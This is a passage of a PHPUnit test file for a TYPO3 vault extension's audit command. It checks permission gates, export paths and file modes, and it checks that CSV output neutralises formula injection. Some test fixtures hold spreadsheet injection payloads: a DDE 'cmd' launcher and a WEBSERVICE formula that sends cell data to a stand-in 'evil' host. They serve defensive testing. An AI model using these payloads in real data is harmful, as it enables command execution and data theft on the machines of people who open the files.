<?php

/*
 * Copyright (c) 2025-2026 Netresearch DTT GmbH
 * SPDX-License-Identifier: GPL-2.0-or-later
 */

declare(strict_types=1);

namespace Netresearch\NrVault\Tests\Unit\Command;

use Netresearch\NrVault\Audit\AuditChainAnchorStoreInterface;
use Netresearch\NrVault\Audit\AuditLogEntry;
use Netresearch\NrVault\Audit\AuditLogServiceInterface;
use Netresearch\NrVault\Audit\Export\AuditChainExport;
use Netresearch\NrVault\Audit\Export\AuditChainExporter;
use Netresearch\NrVault\Audit\Export\AuditChainExporterInterface;
use Netresearch\NrVault\Audit\HashChainVerificationResult;
use Netresearch\NrVault\Command\VaultAuditCommand;
use Netresearch\NrVault\Configuration\ExtensionConfigurationInterface;
use Netresearch\NrVault\Exception\VaultException;
use Netresearch\NrVault\Security\AccessControlServiceInterface;
use Netresearch\NrVault\Security\TechnicalActorContextInterface;
use Netresearch\NrVault\Security\VaultPermission;
use Netresearch\NrVault\Tests\Unit\TestCase;
use org\bovigo\vfs\vfsStream;
use PHPUnit\Framework\Attributes\AllowMockObjectsWithoutExpectations;
use PHPUnit\Framework\Attributes\CoversClass;
use PHPUnit\Framework\Attributes\DataProvider;
use PHPUnit\Framework\Attributes\Test;
use PHPUnit\Framework\MockObject\MockObject;
use ReflectionMethod;
use RuntimeException;
use Symfony\Component\Console\Application;
use Symfony\Component\Console\Tester\CommandTester;
use TYPO3\CMS\Core\Database\Connection;
use TYPO3\CMS\Core\Database\ConnectionPool;
use TYPO3\CMS\Core\Utility\GeneralUtility;

use function in_array;
use function sprintf;

#[CoversClass(VaultAuditCommand::class)]
#[AllowMockObjectsWithoutExpectations]
final class VaultAuditCommandTest extends TestCase
{
    /** vfs path of the refused export, which never reaches the file system. */
    private const EXPORT_PATH = 'exports/audit.csv';

    private const IP_ADDRESS = '127.0.0.1';

    /** File names the export tests write into their temporary directory. */
    private const CSV_EXPORT_FILE = '/audit.csv';

    private const JSON_EXPORT_FILE = '/audit.json';

    private const VERIFY_EXPORT_FILE = 'vfs://exports/b.json';

    private const REMOTE_IP_ADDRESS = '10.0.0.1';

    private AuditLogServiceInterface&MockObject $auditLogService;

    private AuditChainAnchorStoreInterface&MockObject $anchorStore;

    private ConnectionPool&MockObject $connectionPool;

    private AccessControlServiceInterface&MockObject $accessControlService;

    private AuditChainExporterInterface&MockObject $chainExporter;

    /**
     * Permissions the mocked actor holds. Tests that exercise the gate narrow
     * this before executing; every other test runs fully granted.
     *
     * @var list<VaultPermission>
     */
    private array $grantedPermissions = [];

    private CommandTester $commandTester;

    /** @var list<string> */
    private array $tempPaths = [];

    protected function setUp(): void
    {
        parent::setUp();

        $this->auditLogService      = $this->createMock(AuditLogServiceInterface::class);
        $this->anchorStore          = $this->createMock(AuditChainAnchorStoreInterface::class);
        $this->connectionPool       = $this->createMock(ConnectionPool::class);
        $this->accessControlService = $this->createMock(AccessControlServiceInterface::class);
        $this->chainExporter        = $this->createMock(AuditChainExporterInterface::class);
        $this->grantedPermissions   = VaultPermission::cases();
        $this->accessControlService
            ->method('isGranted')
            ->willReturnCallback(
                fn (VaultPermission $permission): bool => in_array($permission, $this->grantedPermissions, true),
            );

        $command = $this->createCommand();

        $application = new Application();
        $application->addCommand($command);

        $this->commandTester = new CommandTester($command);
    }

    protected function tearDown(): void
    {
        foreach ($this->tempPaths as $path) {
            GeneralUtility::rmdir($path, true);
        }

        $this->tempPaths = [];

        parent::tearDown();
    }

    #[Test]
    public function hasCorrectName(): void
    {
        self::assertSame('vault:audit', $this->createCommand()->getName());
    }

    /**
     * One entry per gated mode: the arguments that select it, the permission
     * it must assert, and the exact refusal the operator gets.
     *
     * @return iterable<string, array{0: array<string, string|bool>, 1: VaultPermission, 2: string}>
     */
    public static function gatedModeProvider(): iterable
    {
        yield 'listing' => [
            [],
            VaultPermission::AuditView,
            'Access denied: the "audit.view" permission is required to read the audit log.',
        ];

        yield 'export' => [
            ['--export' => 'vfs://exports/audit.json'],
            VaultPermission::AuditExport,
            'Access denied: the "audit.export" permission is required to export audit entries to a file.',
        ];

        yield 'verify-export' => [
            ['--verify-export' => 'vfs://exports/audit.json'],
            VaultPermission::AuditView,
            'Access denied: the "audit.view" permission is required to verify an audit export file.',
        ];

        yield 'verify' => [
            ['--verify' => true],
            VaultPermission::AuditView,
            'Access denied: the "audit.view" permission is required to verify the audit hash chain.',
        ];

        yield 'reset-anchor' => [
            ['--reset-anchor' => true, '--force' => true],
            VaultPermission::VaultConfigure,
            'Access denied: the "vault.configure" permission is required to reset the audit chain tip anchor.',
        ];
    }

    /**
     * Verification recomputes and compares; it mutates nothing. The same
     * operation therefore answers to the same permission at every entry point —
     * `AuditController::verifyChainAction()`, `vault:audit-verify`,
     * `AuditVerifyTask` and here — so an actor who may read the audit log in
     * the module may also check whether it has been tampered with from a shell.
     */
    #[Test]
    public function verifyIsSatisfiedByAuditViewAloneAndDoesNotAcceptVaultConfigure(): void
    {
        $this->grantedPermissions = [VaultPermission::VaultConfigure];

        $this->auditLogService->expects($this->never())->method('verifyHashChain');

        $exitCode = $this->commandTester->execute(['--verify' => true]);

        self::assertSame(1, $exitCode);
        self::assertStringContainsString(
            'Access denied: the "audit.view" permission is required to verify the audit hash chain.',
            $this->normalizedDisplay(),
        );
    }

    /**
     * The converse, and the reason `--reset-anchor` did not move with
     * `--verify`: resetting clears the truncation anchor and writes into the
     * chain, so it stays vault administration and `audit.view` is not enough.
     */
    #[Test]
    public function resetAnchorIsNotSatisfiedByAuditView(): void
    {
        $this->grantedPermissions = [VaultPermission::AuditView];

        $this->anchorStore->expects($this->never())->method('reset');
        $this->auditLogService->expects($this->never())->method('log');

        $exitCode = $this->commandTester->execute(['--reset-anchor' => true, '--force' => true]);

        self::assertSame(1, $exitCode);
        self::assertStringContainsString(
            'Access denied: the "vault.configure" permission is required to reset the audit chain tip anchor.',
            $this->normalizedDisplay(),
        );
    }

    /**
     * The gap this pins: `vault:audit` asserted no permission whatsoever, so
     * any actor that reached the command could read the credential topology,
     * carry a copy of it off, or clear the truncation anchor.
     *
     * @param array<string, string|bool> $arguments
     */
    #[Test]
    #[DataProvider('gatedModeProvider')]
    public function refusesModeWithoutItsPermission(
        array $arguments,
        VaultPermission $required,
        string $expectedMessage,
    ): void {
        $this->grantedPermissions = array_values(array_filter(
            VaultPermission::cases(),
            static fn (VaultPermission $permission): bool => $permission !== $required,
        ));

        // A refusal must do no work at all — not even the read that would
        // feed the display, and not the audit write that would let an
        // unauthorized shell append to the tamper-evident chain.
        $this->auditLogService->expects($this->never())->method('query');
        $this->auditLogService->expects($this->never())->method('verifyHashChain');
        $this->auditLogService->expects($this->never())->method('log');
        $this->anchorStore->expects($this->never())->method('reset');
        $this->anchorStore->expects($this->never())->method('arm');
        $this->connectionPool->expects($this->never())->method('getConnectionForTable');
        $this->chainExporter->expects($this->never())->method('select');
        $this->chainExporter->expects($this->never())->method('verify');

        $exitCode = $this->commandTester->execute($arguments);

        self::assertSame(1, $exitCode);
        self::assertStringContainsString($expectedMessage, $this->normalizedDisplay());
    }

    /**
     * Holding every OTHER permission is not a substitute: the mode's own
     * permission is the one asserted.
     *
     * This asserts the GATE lets the mode through, not that the mode then
     * succeeds — a passing mode may still fail later on its own
     * preconditions (a reset-anchor with no anchor to reset, say). The
     * functional suite covers the outcomes.
     *
     * @param array<string, string|bool> $arguments
     */
    #[Test]
    #[DataProvider('gatedModeProvider')]
    public function passesTheGateWithOnlyItsPermission(
        array $arguments,
        VaultPermission $required,
        string $refusalMessage,
    ): void {
        $this->grantedPermissions = [$required];
        vfsStream::setup('exports');

        $this->auditLogService->method('query')->willReturn([]);
        $this->chainExporter->method('select')->willReturn(new AuditChainExport(0, 0, 0, 0, 0, null, null, []));
        $this->auditLogService->method('verifyHashChain')->willReturn(HashChainVerificationResult::valid());
        $this->anchorStore->method('sharesConnection')->willReturn(false);
        $this->connectionPool->method('getConnectionForTable')->willReturn($this->createMock(Connection::class));

        $this->commandTester->execute($arguments);

        self::assertStringNotContainsString(
            'Access denied',
            $this->normalizedDisplay(),
            sprintf('Holding %s alone must satisfy this mode, but got: %s', $required->value, $refusalMessage),
        );
    }

    /**
     * The export gate is asserted before the query, so a refused export leaves
     * no file behind — not even an empty or partial one.
     */
    #[Test]
    public function refusedExportWritesNoFile(): void
    {
        vfsStream::setup('exports');
        $exportFile = vfsStream::url(self::EXPORT_PATH);

        $this->grantedPermissions = [VaultPermission::AuditView];

        $exitCode = $this->commandTester->execute([
            '--export' => $exportFile,
            '--format' => 'csv',
        ]);

        self::assertSame(1, $exitCode);
        self::assertFileDoesNotExist($exportFile);
        self::assertStringContainsString(
            'Access denied: the "audit.export" permission is required to export audit entries to a file.',
            $this->normalizedDisplay(),
        );
    }

    /**
     * --verify-export next to another mode would run that mode and never open
     * the file, so a "valid" line could be read as the file's verdict.
     *
     * @return iterable<string, array{array<string, string|bool>}>
     */
    public static function conflictingVerifyExportProvider(): iterable
    {
        yield 'with --export' => [['--export' => 'vfs://exports/a.json', '--verify-export' => self::VERIFY_EXPORT_FILE]];
        yield 'with --verify' => [['--verify' => true, '--verify-export' => self::VERIFY_EXPORT_FILE]];
        yield 'with --reset-anchor' => [['--reset-anchor' => true, '--force' => true, '--verify-export' => self::VERIFY_EXPORT_FILE]];
    }

    /**
     * @param array<string, string|bool> $arguments
     */
    #[DataProvider('conflictingVerifyExportProvider')]
    #[Test]
    public function verifyExportIsRefusedNextToAnotherMode(array $arguments): void
    {
        $this->chainExporter->expects($this->never())->method('verify');
        $this->chainExporter->expects($this->never())->method('select');
        $this->auditLogService->expects($this->never())->method('verifyHashChain');
        $this->anchorStore->expects($this->never())->method('reset');

        self::assertSame(1, $this->commandTester->execute($arguments));
        self::assertStringContainsString('cannot be combined', $this->normalizedDisplay());
    }

    /**
     * An empty `--export=` is not an export — it falls through to the console
     * display, so it must be gated on `audit.view`, not `audit.export`.
     */
    #[Test]
    public function emptyExportOptionIsGatedAsDisplay(): void
    {
        $this->grantedPermissions = [VaultPermission::AuditView];

        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->willReturn([]);

        $exitCode = $this->commandTester->execute(['--export' => '']);

        self::assertSame(0, $exitCode);
        self::assertStringNotContainsString('Access denied', $this->normalizedDisplay());
    }

    #[Test]
    public function showsInfoWhenNoEntriesFound(): void
    {
        $this->auditLogService
            ->method('query')
            ->willReturn([]);

        $exitCode = $this->commandTester->execute([]);

        self::assertSame(0, $exitCode);
        self::assertStringContainsString('No audit entries found', $this->commandTester->getDisplay());
    }

    #[Test]
    public function outputsTableFormat(): void
    {
        $entry = AuditLogEntry::fromDatabaseRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'test-secret',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'actor_username'    => 'admin',
            'actor_type'        => 'be_user',
            'ip_address'        => self::IP_ADDRESS,
            'entry_hash'        => 'abc123def456',
            'previous_hash'     => 'prev123',
            'context'           => '{}',
        ]);

        $this->auditLogService
            ->method('query')
            ->willReturn([$entry]);

        $exitCode = $this->commandTester->execute([]);

        self::assertSame(0, $exitCode);
        $display = $this->commandTester->getDisplay();
        self::assertStringContainsString('test-secret', $display);
        self::assertStringContainsString('read', $display);
        self::assertStringContainsString('admin', $display);
        self::assertStringContainsString('Total: 1 entries', $display);
    }

    #[Test]
    public function outputsJsonFormat(): void
    {
        $entry = AuditLogEntry::fromDatabaseRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'json-test',
            'action'            => 'create',
            'success'           => 1,
            'actor_uid'         => 2,
            'actor_username'    => 'editor',
            'actor_type'        => 'be_user',
            'ip_address'        => '192.168.1.1',
            'entry_hash'        => 'hash123',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);

        $this->auditLogService
            ->method('query')
            ->willReturn([$entry]);

        $exitCode = $this->commandTester->execute([
            '--format' => 'json',
        ]);

        self::assertSame(0, $exitCode);
        $display = $this->commandTester->getDisplay();
        self::assertJson($display);
        self::assertStringContainsString('"secretIdentifier": "json-test"', $display);
    }

    #[Test]
    public function outputsCsvFormat(): void
    {
        $entry = AuditLogEntry::fromDatabaseRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'csv-test',
            'action'            => 'delete',
            'success'           => 0,
            'actor_uid'         => 1,
            'actor_username'    => 'admin',
            'actor_type'        => 'be_user',
            'ip_address'        => self::REMOTE_IP_ADDRESS,
            'entry_hash'        => 'csvhash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);

        $this->auditLogService
            ->method('query')
            ->willReturn([$entry]);

        $exitCode = $this->commandTester->execute([
            '--format' => 'csv',
        ]);

        self::assertSame(0, $exitCode);
        $display = $this->commandTester->getDisplay();
        self::assertStringContainsString('timestamp,secret_identifier,action', $display);
        self::assertStringContainsString('csv-test,delete,0', $display);
    }

    #[Test]
    public function filtersbyIdentifier(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(
                $this->callback(fn ($filter): bool => $filter !== null && $filter->secretIdentifier === 'filtered-secret'),
                50,
                0,
            )
            ->willReturn([]);

        $this->commandTester->execute([
            '--identifier' => 'filtered-secret',
        ]);
    }

    #[Test]
    public function filtersByAction(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(
                $this->callback(fn ($filter): bool => $filter !== null && $filter->action === 'rotate'),
                50,
                0,
            )
            ->willReturn([]);

        $this->commandTester->execute([
            '--action' => 'rotate',
        ]);
    }

    #[Test]
    public function filtersByActor(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(
                $this->callback(fn ($filter): bool => $filter !== null && $filter->actorUid === 42),
                50,
                0,
            )
            ->willReturn([]);

        $this->commandTester->execute([
            '--actor' => '42',
        ]);
    }

    #[Test]
    public function verifyHashChainSuccess(): void
    {
        $this->auditLogService
            ->method('verifyHashChain')
            ->willReturn(HashChainVerificationResult::valid());

        $exitCode = $this->commandTester->execute([
            '--verify' => true,
        ]);

        self::assertSame(0, $exitCode);
        self::assertStringContainsString('Hash chain is valid', $this->commandTester->getDisplay());
    }

    #[Test]
    public function verifyHashChainFailure(): void
    {
        $this->auditLogService
            ->method('verifyHashChain')
            ->willReturn(HashChainVerificationResult::invalid([123 => 'Hash mismatch']));

        $exitCode = $this->commandTester->execute([
            '--verify' => true,
        ]);

        self::assertSame(1, $exitCode);
        $display = $this->commandTester->getDisplay();
        self::assertStringContainsString('FAILED', $display);
        self::assertStringContainsString('123', $display);
        self::assertStringContainsString('Hash mismatch', $display);
    }

    #[Test]
    public function verifyHashChainDisplaysWarnings(): void
    {
        $this->auditLogService
            ->method('verifyHashChain')
            ->willReturn(HashChainVerificationResult::valid([5 => 'HMAC key epoch boundary: 0 -> 1']));

        $exitCode = $this->commandTester->execute([
            '--verify' => true,
        ]);

        self::assertSame(0, $exitCode);
        $display = $this->commandTester->getDisplay();
        self::assertStringContainsString('Hash chain is valid', $display);
        self::assertStringContainsString('1 warning(s) detected', $display);
        self::assertStringContainsString('epoch boundary', $display);
    }

    /**
     * A stream wrapper has no owner-only mode and may send the rows anywhere,
     * so the export takes a local path only, and refuses before reading.
     *
     * @return iterable<string, array{string}>
     */
    public static function streamWrapperTargetProvider(): iterable
    {
        yield 'php://' => ['php://memory'];
        yield 'ftp://' => ['ftp://example.org/audit.json'];
        yield 'phar://' => ['phar:///tmp/x.phar/audit.json'];
    }

    #[DataProvider('streamWrapperTargetProvider')]
    #[Test]
    public function anExportToAStreamWrapperIsRefused(string $target): void
    {
        $this->chainExporter->expects($this->never())->method('select');

        self::assertSame(1, $this->commandTester->execute(['--export' => $target]));
        self::assertStringContainsString('takes a local file path, not a stream wrapper', $this->normalizedDisplay());
    }

    /**
     * Whatever the umask, the export file is readable by its owner only.
     */
    #[Test]
    public function theExportFileIsOwnerOnlyUnderAPermissiveUmask(): void
    {
        $this->stubExport([AuditChainExporter::exportRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'owner_only',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'entry_hash'        => 'hash',
            'previous_hash'     => '',
            'context'           => '{}',
        ])]);
        $exportFile = $this->createTempDir() . self::JSON_EXPORT_FILE;

        $previous = umask(0o000);

        try {
            $exitCode = $this->commandTester->execute(['--export' => $exportFile]);
        } finally {
            umask($previous);
        }

        self::assertSame(0, $exitCode, $this->commandTester->getDisplay());
        clearstatcache();
        self::assertSame(0o600, fileperms($exportFile) & 0o777);
    }

    #[Test]
    public function exportsToFile(): void
    {
        $entry = AuditChainExporter::exportRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'exported',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'actor_username'    => 'admin',
            'actor_type'        => 'be_user',
            'ip_address'        => self::IP_ADDRESS,
            'entry_hash'        => 'exporthash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);

        $this->stubExport([$entry]);

        $exportFile = $this->createTempDir() . self::JSON_EXPORT_FILE;

        $exitCode = $this->commandTester->execute([
            '--export' => $exportFile,
        ]);

        self::assertSame(0, $exitCode);
        self::assertFileExists($exportFile);
        $content = file_get_contents($exportFile);
        self::assertJson($content);
        self::assertStringContainsString('exported', $content);
    }

    /**
     * A failed write aborts the export with a VaultException, whichever
     * format is written. The test stream refuses the first write, which is
     * the failed write writeOrFail() guards against. The writers are private,
     * and the command refuses stream-wrapper paths, so they are called
     * directly.
     */
    #[Test]
    #[DataProvider('exportWriterProvider')]
    public function aFailedWriteAbortsTheExportWithAVaultException(string $writer): void
    {
        $entry = AuditChainExporter::exportRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'exported',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'actor_username'    => 'admin',
            'actor_type'        => 'be_user',
            'ip_address'        => self::IP_ADDRESS,
            'entry_hash'        => 'exporthash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);
        $export = new AuditChainExport(1, 1, 1, 1, 1, null, null, [$entry]);

        CsvLineRefusingStream::$refuseEverything = true;
        CsvLineRefusingStream::$csvLines         = 0;
        stream_wrapper_register(CsvLineRefusingStream::SCHEME, CsvLineRefusingStream::class);

        try {
            $handle = fopen(CsvLineRefusingStream::SCHEME . '://export', 'wb');
            self::assertIsResource($handle);

            try {
                (new ReflectionMethod(VaultAuditCommand::class, $writer))->invoke($this->createCommand(), $handle, $export);
                self::fail('A failed write must abort the export.');
            } catch (VaultException $exception) {
                self::assertSame('could not write to the export file', $exception->getMessage());
                self::assertSame(7005647479, $exception->getCode());
            } finally {
                fclose($handle);
            }
        } finally {
            CsvLineRefusingStream::$refuseEverything = false;
            stream_wrapper_unregister(CsvLineRefusingStream::SCHEME);
        }
    }

    /**
     * @return iterable<string, array{string}>
     */
    public static function exportWriterProvider(): iterable
    {
        yield 'json' => ['writeJsonExport'];
        yield 'csv' => ['writeCsvExport'];
    }

    /**
     * fputcsv() reports a failed write as false; the CSV writer turns that
     * into the VaultException with the code of the line that failed. The
     * stream accepts the "# key: value" metadata lines and then refuses the
     * N-th CSV line: 1 is the header, 2 the first row.
     */
    #[Test]
    #[DataProvider('csvLineFailureProvider')]
    public function aRefusedCsvLineAbortsTheExportWithItsCode(int $failingCsvLine, int $expectedCode): void
    {
        $entry = AuditChainExporter::exportRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'exported',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'actor_username'    => 'admin',
            'actor_type'        => 'be_user',
            'ip_address'        => self::IP_ADDRESS,
            'entry_hash'        => 'exporthash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);
        $export = new AuditChainExport(1, 1, 1, 1, 1, null, null, [$entry]);

        CsvLineRefusingStream::$failingCsvLine = $failingCsvLine;
        CsvLineRefusingStream::$csvLines       = 0;
        stream_wrapper_register(CsvLineRefusingStream::SCHEME, CsvLineRefusingStream::class);

        try {
            $handle = fopen(CsvLineRefusingStream::SCHEME . '://export.csv', 'wb');
            self::assertIsResource($handle);

            try {
                (new ReflectionMethod(VaultAuditCommand::class, 'writeCsvExport'))->invoke($this->createCommand(), $handle, $export);
                self::fail('A refused CSV line must abort the export.');
            } catch (VaultException $exception) {
                self::assertSame('could not write to the export file', $exception->getMessage());
                self::assertSame($expectedCode, $exception->getCode());
            } finally {
                fclose($handle);
            }
        } finally {
            stream_wrapper_unregister(CsvLineRefusingStream::SCHEME);
        }

        self::assertSame($failingCsvLine, CsvLineRefusingStream::$csvLines, 'the writer must stop at the refused line');
    }

    /**
     * @return iterable<string, array{int, int}>
     */
    public static function csvLineFailureProvider(): iterable
    {
        yield 'header line' => [1, 7587470477];
        yield 'first row' => [2, 8923280063];
    }

    #[Test]
    public function appliesLimit(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(null, 25, 0)
            ->willReturn([]);

        $this->commandTester->execute([
            '--limit' => '25',
        ]);
    }

    #[Test]
    public function handlesVaultException(): void
    {
        $this->auditLogService
            ->method('query')
            ->willThrowException(new VaultException('Audit query failed'));

        $exitCode = $this->commandTester->execute([]);

        self::assertSame(1, $exitCode);
        self::assertStringContainsString('Audit query failed', $this->commandTester->getDisplay());
    }

    #[Test]
    public function filtersBySinceDate(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(
                $this->callback(fn ($filter): bool => $filter !== null && $filter->since !== null),
                50,
                0,
            )
            ->willReturn([]);

        $this->commandTester->execute([
            '--since' => '2024-01-01',
        ]);
    }

    #[Test]
    public function filtersByUntilDate(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(
                $this->callback(fn ($filter): bool => $filter !== null && $filter->until !== null),
                50,
                0,
            )
            ->willReturn([]);

        $this->commandTester->execute([
            '--until' => '2024-12-31 23:59:59',
        ]);
    }

    #[Test]
    public function filtersBySuccessStatus(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(
                $this->callback(fn ($filter): bool => $filter !== null && $filter->success === true),
                50,
                0,
            )
            ->willReturn([]);

        $this->commandTester->execute([
            '--success' => 'true',
        ]);
    }

    #[Test]
    public function showsFailedEntriesInTable(): void
    {
        $entry = AuditLogEntry::fromDatabaseRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'failed-secret',
            'action'            => 'read',
            'success'           => 0,
            'actor_uid'         => 1,
            'actor_username'    => 'hacker',
            'actor_type'        => 'be_user',
            'ip_address'        => '192.168.1.100',
            'entry_hash'        => 'failhash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);

        $this->auditLogService
            ->method('query')
            ->willReturn([$entry]);

        $exitCode = $this->commandTester->execute([]);

        self::assertSame(0, $exitCode);
        $display = $this->commandTester->getDisplay();
        self::assertStringContainsString('failed-secret', $display);
        self::assertStringContainsString('✗', $display);
    }

    #[Test]
    public function outputsMultipleEntriesAsJson(): void
    {
        $entries = [
            AuditLogEntry::fromDatabaseRow([
                'uid'               => 1,
                'crdate'            => 1704067200,
                'secret_identifier' => 'secret-1',
                'action'            => 'create',
                'success'           => 1,
                'actor_uid'         => 1,
                'actor_username'    => 'admin',
                'actor_type'        => 'be_user',
                'ip_address'        => self::IP_ADDRESS,
                'entry_hash'        => 'hash1',
                'previous_hash'     => '',
                'context'           => '{}',
            ]),
            AuditLogEntry::fromDatabaseRow([
                'uid'               => 2,
                'crdate'            => 1704153600,
                'secret_identifier' => 'secret-2',
                'action'            => 'read',
                'success'           => 1,
                'actor_uid'         => 2,
                'actor_username'    => 'editor',
                'actor_type'        => 'be_user',
                'ip_address'        => self::REMOTE_IP_ADDRESS,
                'entry_hash'        => 'hash2',
                'previous_hash'     => 'hash1',
                'context'           => '{}',
            ]),
        ];

        $this->auditLogService
            ->method('query')
            ->willReturn($entries);

        $exitCode = $this->commandTester->execute([
            '--format' => 'json',
        ]);

        self::assertSame(0, $exitCode);
        $display = $this->commandTester->getDisplay();
        self::assertJson($display);
        $decoded = json_decode($display, true);
        self::assertCount(2, $decoded);
    }

    #[Test]
    public function handlesInvalidSinceDate(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(null, 50, 0)
            ->willReturn([]);

        $this->commandTester->execute([
            '--since' => 'not-a-valid-date',
        ]);
    }

    #[Test]
    public function combinesMultipleFilters(): void
    {
        $this->auditLogService
            ->expects($this->once())
            ->method('query')
            ->with(
                $this->callback(fn ($filter): bool => $filter !== null
                    && $filter->secretIdentifier === 'multi-filter'
                    && $filter->action === 'read'
                    && $filter->actorUid === 5),
                100,
                0,
            )
            ->willReturn([]);

        $this->commandTester->execute([
            '--identifier' => 'multi-filter',
            '--action'     => 'read',
            '--actor'      => '5',
            '--limit'      => '100',
        ]);
    }

    #[Test]
    public function exportsToCsvFormat(): void
    {
        $entry = AuditChainExporter::exportRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'csv-export',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'actor_username'    => 'admin',
            'actor_type'        => 'be_user',
            'ip_address'        => self::IP_ADDRESS,
            'entry_hash'        => 'csvhash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);

        $this->stubExport([$entry]);

        $exportFile = $this->createTempDir() . self::CSV_EXPORT_FILE;

        $exitCode = $this->commandTester->execute([
            '--export' => $exportFile,
            '--format' => 'csv',
        ]);

        self::assertSame(0, $exitCode);
        self::assertFileExists($exportFile);
        $content = file_get_contents($exportFile);
        self::assertStringContainsString('csv-export', $content);
    }

    #[Test]
    public function csvConsoleOutputNeutralizesFormulaInjection(): void
    {
        $entry = AuditLogEntry::fromDatabaseRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => '=1+1',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'actor_username'    => '@SUM(A1)',
            'actor_type'        => 'be_user',
            'ip_address'        => self::REMOTE_IP_ADDRESS,
            'entry_hash'        => 'csvhash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);

        $this->auditLogService
            ->method('query')
            ->willReturn([$entry]);

        $exitCode = $this->commandTester->execute([
            '--format' => 'csv',
        ]);

        self::assertSame(0, $exitCode);
        $display = $this->commandTester->getDisplay();
        self::assertStringContainsString("'=1+1", $display);
        self::assertStringContainsString("'@SUM(A1)", $display);
        self::assertStringNotContainsString(',=1+1', $display);
        self::assertStringNotContainsString(',@SUM(A1)', $display);
    }

    #[Test]
    public function csvExportFileNeutralizesFormulaInUserAgentAndRequestId(): void
    {
        $entry = AuditChainExporter::exportRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'benign_id',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'actor_username'    => 'admin',
            'actor_type'        => 'be_user',
            'ip_address'        => self::REMOTE_IP_ADDRESS,
            'user_agent'        => "=cmd|'/c calc'!A1",
            'request_id'        => '@SUM(1+1)',
            'entry_hash'        => 'hash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);

        $this->stubExport([$entry]);

        $exportFile = $this->createTempDir() . self::CSV_EXPORT_FILE;

        $exitCode = $this->commandTester->execute([
            '--export' => $exportFile,
            '--format' => 'csv',
        ]);

        self::assertSame(0, $exitCode);
        $content = (string) file_get_contents($exportFile);
        self::assertStringContainsString("'=cmd|'/c calc'!A1", $content);
        self::assertStringContainsString("'@SUM(1+1)", $content);
        self::assertStringContainsString('benign_id', $content);
        self::assertStringNotContainsString("'benign_id", $content);
    }

    #[Test]
    public function csvExportFileDoesNotBreakOutOfQuotedCellOnBackslashQuote(): void
    {
        // Literal bytes: x\",=WEBSERVICE("http://evil/"&A1),y
        // With fputcsv's proprietary escape ('\\') the \" sequence is written
        // through unchanged and closes the quoted cell, so =WEBSERVICE(...)
        // becomes a cell of its own that the formula sanitizer never saw.
        $payload = 'x\\",=WEBSERVICE("http://evil/"&A1),y';

        $entry = AuditChainExporter::exportRow([
            'uid'               => 1,
            'crdate'            => 1704067200,
            'secret_identifier' => 'benign_id',
            'action'            => 'read',
            'success'           => 1,
            'actor_uid'         => 1,
            'actor_username'    => 'admin',
            'actor_type'        => 'be_user',
            'ip_address'        => self::REMOTE_IP_ADDRESS,
            'user_agent'        => $payload,
            'request_id'        => '',
            'entry_hash'        => 'hash',
            'previous_hash'     => '',
            'context'           => '{}',
        ]);

        $this->stubExport([$entry]);

        $exportFile = $this->createTempDir() . self::CSV_EXPORT_FILE;

        $exitCode = $this->commandTester->execute([
            '--export' => $exportFile,
            '--format' => 'csv',
        ]);

        self::assertSame(0, $exitCode);
        $content = (string) file_get_contents($exportFile);

        // Emitted bytes: the embedded double quote is RFC-4180 doubled ("")
        // instead of being left as the backslash-escaped \" of the vulnerable
        // output, so the cell stays closed.
        self::assertStringContainsString('"x\\"",=WEBSERVICE(""http://evil/""&A1),y"', $content);
        self::assertStringNotContainsString('"x\\",=WEBSERVICE(', $content);

        // Strict re-parse (no proprietary escaping): the payload must survive
        // as exactly one cell and must not produce any formula cell.
        $rows = $this->parseCsvStrict($content);
        self::assertCount(2, $rows);

        $columnIndex = array_search('user_agent', $rows[0], true);
        self::assertIsInt($columnIndex);
        self::assertSame($payload, $rows[1][$columnIndex]);
        self::assertSameSize($rows[0], $rows[1]);

        foreach ($rows[1] as $cell) {
            self::assertStringStartsNotWith('=', (string) $cell);
        }
    }

    /**
     * The audit verification actor is not the reader: configuring only
     * `auditorBeUserUid` leaves `--as-audit-reader` refused, and no actor is
     * entered.
     */
    #[Test]
    public function asAuditReaderWithoutAConfiguredReaderIsRefused(): void
    {
